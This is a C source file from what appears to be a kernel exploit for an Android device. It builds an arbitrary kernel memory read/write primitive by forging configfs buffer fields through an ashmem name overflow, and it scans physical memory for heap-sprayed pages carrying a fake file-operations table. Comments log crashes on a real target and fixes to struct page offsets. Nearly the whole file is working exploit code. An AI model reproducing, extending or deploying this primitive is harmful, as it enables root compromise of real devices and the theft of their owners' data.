/*
 * hvc_rw — configfs arb-rw fast primitive + owned-page scan.
 * Layer: primitive.
 * Target-agnostic logic; all device-specific offsets live in target.h.
 */
#include "common.h"
#include <poll.h>
#include <dirent.h>
#include <sys/ioctl.h>
#include <sys/un.h>
#include <grp.h>
#include <termios.h>
#include <fnmatch.h>

#include "hvc_rw.h"

static int hvc_forge(struct hvc_rw *h, uintptr_t blk) {
  unsigned char blob[128];
  memset(blob, 0, sizeof(blob));
  put64(blob, CFG_PAGE_OFF - ASHMEM_NAME_PREFIX_LEN, blk);
  put64(blob, CFG_BIN_BUFFER_OFF - ASHMEM_NAME_PREFIX_LEN, blk);
  put32(blob, CFG_BIN_BUFFER_SIZE_OFF - ASHMEM_NAME_PREFIX_LEN, 0x0ffffff0);
  put32(blob, CFG_CB_MAX_SIZE_OFF - ASHMEM_NAME_PREFIX_LEN, 0);
  if (try_set_ashmem_name_blob(h->fd, blob, sizeof(blob)) != 0)
    return -1;
  h->blk = blk;
  return 0;
}

/* Serialized against the legacy primitives via g_cfg_lock (util.c,
 * recursive): every read/write below takes it around the whole operation so
 * the cached block window cannot be forged away mid-sequence. */
void g_cfg_lock_enter(void);
void g_cfg_lock_leave(void);

int hvc_read64(struct hvc_rw *h, uintptr_t va, uint64_t *out) {
  uintptr_t blk = va & ~0xffffffULL;
  int rc = -1;
  g_cfg_lock_enter();
  if ((blk == h->blk || hvc_forge(h, blk) == 0) &&
      pread(h->fd, out, 8, (off_t)(va & 0xffffffULL)) == 8)
    rc = 0;
  else
    h->blk = (uintptr_t)~0ULL;
  g_cfg_lock_leave();
  return rc;
}

int hvc_read_at(struct hvc_rw *h, uintptr_t va, void *out, size_t len) {
  uintptr_t blk = va & ~0xffffffULL;
  int rc = -1;
  g_cfg_lock_enter();
  if ((blk == h->blk || hvc_forge(h, blk) == 0) &&
      pread(h->fd, out, len, (off_t)(va & 0xffffffULL)) == (ssize_t)len)
    rc = 0;
  else
    h->blk = (uintptr_t)~0ULL;
  g_cfg_lock_leave();
  return rc;
}

int hvc_write_at(struct hvc_rw *h, uintptr_t va, const void *data,
                 size_t len) {
  uintptr_t blk = va & ~0xffffffULL;
  int rc = -1;
  g_cfg_lock_enter();
  if ((blk == h->blk || hvc_forge(h, blk) == 0) &&
      pwrite(h->fd, data, len, (off_t)(va & 0xffffffULL)) == (ssize_t)len)
    rc = 0;
  else
    h->blk = (uintptr_t)~0ULL;
  g_cfg_lock_leave();
  return rc;
}

/* Locate order-3 blocks we GENUINELY own.  The reclaim sent the same 64KB
 * payload through the held socketpairs, so every captured frag page carries
 * the fake-fops table bytes at +0x180; the slots at +0x08/+0x10 were mutated
 * post-send on the captured page only, so the signature starts at +0x1a0.
 * Blocks whose skbs are still queued (never drained) are pinned ours for the
 * life of the relay -- unlike page_base+0x9350.. , whose read-back "verify"
 * passed while the pages were actually foreign (order3_hold_end released the
 * absorb pile): the vtn array tail got recycled and strlen(NULL) oopsed in
 * context_struct_to_string (hiview, pstore 337s).  Verify via struct page
 * (mm_types.h: mapping@0x08, _mapcount@0x18, _refcount@0x1c): OURS iff
 * refcount>=1 (buddy-freed => 0), mapcount==-1 (unmapped frag), mapping==0
 * (not slab/page-cache/anon).  Returns up to `want` 32KB-aligned VAs. */
extern uintptr_t phys_memstart;
extern uintptr_t vmemmap_runtime;
int resolve_vmemmap_base(int fd); /* vmemmap.c: from mem_section[]; called by
                                   * hvc3_find_owned.  Fails on WLZ: the
                                   * section-array roots are kmalloc'd (8B
                                   * align) but relaxing the page-align gate
                                   * accepted a bogus chunk -> wrong base ->
                                   * calibration fault.  Needs value-level
                                   * validation before adoption. */

static int hvc3_page_held(int fd, uintptr_t va) {
  /* the compile-time VMEMMAP_START constant is NOT valid on this kernel
   * (reading it oopsed copy_to_user at ffffffff03600000, pmd=0, pstore
   * 415s): use ONLY the runtime-discovered sparsemem base, and bound the
   * pfn to the 8 GB part so a wrong phys_memstart cannot escape it. */
  if (!vmemmap_runtime)
    return 0;
  uintptr_t pfn = (va - DIRECT_MAP_BASE + phys_memstart) >> 12;
  if (pfn >= 0x200000)
    return 0;
  uintptr_t page = vmemmap_runtime + pfn * STRUCT_PAGE_SIZE;
  /* v5.10 struct page: mapping@0x18, index@0x20, private@0x28,
   * _mapcount@0x30 (u32), _refcount@0x34 (u32).  The old 0x08/0x18/0x1c
   * offsets are the pre-5.10 layout and only ever matched by accident. */
  uint64_t mapping = kernel_read64(fd, page + STRUCT_SLAB_CACHE_OFF);
  uint64_t mr = kernel_read64(fd, page + STRUCT_PAGE_TYPE_OFF);
  uint32_t mapcount = (uint32_t)mr;
  uint32_t refcount = (uint32_t)(mr >> 32);
  return mapping == 0 && mapcount == 0xffffffffu && refcount >= 1 &&
         refcount < 0x10000;
}

/* System RAM ranges from /proc/iomem: the configfs read is a plain
 * copy_to_user from the (already-mapped) linear VA, so a block that falls
 * in a hole between banks faults the kernel.  Scan may only touch phys
 * inside these ranges. */
#define IOMEM_MAX 32
static uintptr_t iomem_lo[IOMEM_MAX], iomem_hi[IOMEM_MAX];
static int iomem_cnt;

static void hvc3_iomem_init(void) {
  if (iomem_cnt)
    return;
  FILE *fp = fopen("/proc/iomem", "r");
  if (!fp)
    return;
  char line[256];
  while (fgets(line, sizeof(line), fp) && iomem_cnt < IOMEM_MAX) {
    if (!strstr(line, "System RAM"))
      continue;
    unsigned long long a, b;
    if (sscanf(line, "%llx - %llx", &a, &b) == 2) {
      iomem_lo[iomem_cnt] = (uintptr_t)a;
      iomem_hi[iomem_cnt] = (uintptr_t)b + 1;
      iomem_cnt++;
    }
  }
  fclose(fp);
}

static int hvc3_in_ram(uintptr_t phys) {
  if (!iomem_cnt)
    return 1; /* no table -> cannot filter; caller keeps other guards */
  for (int i = 0; i < iomem_cnt; i++)
    if (phys >= iomem_lo[i] && phys + 0x200000 <= iomem_hi[i])
      return 1;
  return 0;
}

int hvc3_find_owned(struct hvc_rw *h, uintptr_t page_base, uintptr_t out[4],
                    int want) {
  static unsigned char sig[64];
  static unsigned char buf[0x200000];
  hvc3_iomem_init();
  if (!vmemmap_runtime)
    resolve_vmemmap_base(h->fd);
  /* calibrate: the order-3 block CONTAINING page_base is provably ours
   * (captured skb frag; test the head page -- tails carry no refcount).
   * If the held-test cannot see THAT, the vmemmap base is bogus -> trust
   * nothing, skip rename. */
  uintptr_t pb_head = page_base & ~0x7fffULL;
  if (!vmemmap_runtime || !hvc3_page_held(h->fd, pb_head)) {
    pr_warning("hvc3: vmemmap unverified (runtime=%016llx head=%016llx) "
               "-- no owned scan\n",
               (unsigned long long)vmemmap_runtime,
               (unsigned long long)pb_head);
    return 0;
  }
  if (hvc_read_at(h, page_base + 0x1a0, sig, 64) != 0)
    return 0;
  int found = 0;
  uintptr_t lo = (page_base > 0x2000000ULL) ? (page_base - 0x2000000ULL)
                                            : 0;
  lo &= ~0xffffffULL;
  uintptr_t hi = (page_base + 0x2000000ULL) & ~0xffffffULL;
  /* never read past the linear map of RAM (8 GB part): unmapped linear VA
   * would fault inside our own pwrite path */
  uintptr_t rend = DIRECT_MAP_BASE + 0x1f0000000ULL;
  if (hi > rend)
    hi = rend;
  for (uintptr_t blk = lo; blk <= hi && found < want; blk += 0x200000) {
    uintptr_t phys = blk - DIRECT_MAP_BASE + phys_memstart;
    if (!hvc3_in_ram(phys))
      continue; /* bank hole: copy_to_user would fault */
    if (hvc_read_at(h, blk, buf, sizeof(buf)) != 0)
      continue;
    for (uintptr_t off = 0; off + 0x1a0 + 64 <= sizeof(buf); off += 0x8000) {
      if (memcmp(buf + off + 0x1a0, sig, 64) != 0)
        continue;
      uintptr_t cand = blk + off;
      if (cand == page_base || (cand > page_base && cand - page_base < 0x10000))
        continue; /* keep block0 and its neighbor (stamp zone) intact */
      if (!hvc3_page_held(h->fd, cand))
        continue; /* signature survived but page is back on buddy */
      int dup = 0;
      for (int i = 0; i < found; i++) {
        if (out[i] == cand)
          dup = 1;
      }
      if (!dup) {
        out[found++] = cand;
        if (found >= want)
          break;
      }
    }
  }
  return found;
}